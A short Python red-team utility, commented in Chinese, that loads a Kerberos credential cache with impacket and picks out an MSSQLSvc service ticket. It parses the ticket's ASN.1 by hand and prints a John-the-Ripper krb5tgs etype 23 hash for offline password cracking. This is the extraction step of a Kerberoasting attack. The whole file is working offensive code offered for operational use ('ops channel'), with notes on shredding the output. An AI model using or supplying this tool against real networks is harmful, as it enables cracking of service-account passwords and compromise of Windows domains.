# -*- coding: utf-8 -*-
"""TGS ccache → john krb5tgs(etype 23) 哈希提取器（Wave A ops 通道 · M4 先例同型）。

用法: rt_extract.py <ccache> <account> <realm> <spn-with-tilde>
凭据纪律: 输出只写临时 hash 文件，本脚本不含任何凭据值；用后 shred。
"""
import base64
import binascii
import sys


def read_tlv(buf, pos):
    """返回 (tag, content_bytes, next_pos)。支持长长度型。"""
    tag = buf[pos]
    pos += 1
    ln = buf[pos]
    pos += 1
    if ln & 0x80:
        nbytes = ln & 0x7F
        ln = int.from_bytes(buf[pos:pos + nbytes], "big")
        pos += nbytes
    return tag, buf[pos:pos + ln], pos + ln


def children(b):
    out = []
    pos = 0
    while pos < len(b):
        tag, content, pos = read_tlv(b, pos)
        out.append((tag, content))
    return out


def main():
    ccache_path, account, realm, spn_tilde = sys.argv[1:5]
    sys.path.insert(0, "/usr/lib/python3/dist-packages")
    try:
        from impacket.ccache import CCache
    except ImportError:
        import importlib.util
        spec = importlib.util.find_spec("impacket")
        sys.path.insert(0, spec.submodule_search_locations[0])
        from impacket.ccache import CCache

    cc = CCache.loadFile(ccache_path)
    cipher = None
    etype = None
    for cred in cc.credentials:
        server = cred["server"].prettyPrint()
        if "MSSQLSvc" not in server:
            continue
        ticket = cred["ticket"]
        raw = bytes(ticket) if not isinstance(ticket, (bytes, bytearray)) else ticket
        # Ticket ::= [APPLICATION 1] SEQUENCE
        tag, content, _ = read_tlv(raw, 0)
        if tag != 0x61:
            continue
        tag, seq_b, _ = read_tlv(content, 0)
        fields = children(seq_b)
        enc_part = None
        for t, c in fields:
            if t == 0x30 and enc_part is None and len(fields) >= 3 and (t, c) == fields[3]:
                enc_part = c
        if enc_part is None and len(fields) >= 4 and fields[3][0] == 0x30:
            enc_part = fields[3][1]
        if enc_part is None:
            continue
        ef = children(enc_part)
        etype = int.from_bytes(ef[0][1], "big")
        cipher_field = ef[-1] if ef[-1][0] == 0x04 else ef[2]
        cipher = cipher_field[1]
        break
    if cipher is None or etype != 23:
        print(f"EXTRACT_FAIL: etype={etype} (需 etype 23 arcfour)", file=sys.stderr)
        sys.exit(1)
    cksum = binascii.hexlify(cipher[:16]).decode()
    edata2 = base64.b64encode(cipher[16:]).decode()
    line = f"$krb5tgs$23$*{account}${realm}${spn_tilde}*$" + cksum + "$" + edata2
    sys.stdout.write(line + "\n")


if __name__ == "__main__":
    main()
